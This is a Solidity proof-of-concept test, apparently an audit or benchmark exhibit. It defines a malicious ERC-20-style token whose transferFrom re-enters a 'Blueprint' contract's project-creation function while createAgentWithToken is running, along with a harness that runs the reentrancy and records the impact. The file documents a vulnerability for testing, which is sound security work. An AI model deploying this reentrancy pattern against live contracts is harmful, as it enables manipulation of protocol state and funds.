// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_205_L14_r1 {
    function createProjectIDAndDeploymentRequest(
        bytes32 projectId,
        string memory base64Proposal,
        string memory serverURL
    ) external returns (bytes32);
}

contract MaliciousToken_205_L14_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    IBlueprint_205_L14_r1 public blueprint;
    bytes32 public projectId;
    string public base64Proposal;
    string public serverURL2;
    bool public reentered;

    constructor(IBlueprint_205_L14_r1 _blueprint) {
        blueprint = _blueprint;
    }

    function mint(address to, uint256 amount) public {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) public returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) public returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        if (!reentered) {
            reentered = true;
            blueprint.createProjectIDAndDeploymentRequest(projectId, base64Proposal, serverURL2);
        }
        return true;
    }

    function setAttackParams(bytes32 _projectId, string memory _base64Proposal, string memory _serverURL2) public {
        projectId = _projectId;
        base64Proposal = _base64Proposal;
        serverURL2 = _serverURL2;
    }
}

contract Exploit_205_L14_r1 is ExhibitHarness {
    MaliciousToken_205_L14_r1 token;
    address attacker = address(0xBEEF);
    bytes32 projectId = bytes32(uint256(1));
    string base64Proposal = "proposal";
    string serverURL = "url1";
    string serverURL2 = "url2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        token = new MaliciousToken_205_L14_r1(IBlueprint_205_L14_r1(address(blueprint)));
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.mint(attacker, 1000e18);
        vm.prank(attacker);
        token.approve(address(blueprint), 1000e18);

        token.setAttackParams(projectId, base64Proposal, serverURL2);

        _victim(attacker);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token));

        vm.prank(attacker);
        blueprint.createAgentWithToken(projectId, base64Proposal, address(0), serverURL, address(token));

        assertEq(token.balanceOf(attacker), 900e18, "attacker should lose fee");
    }
}
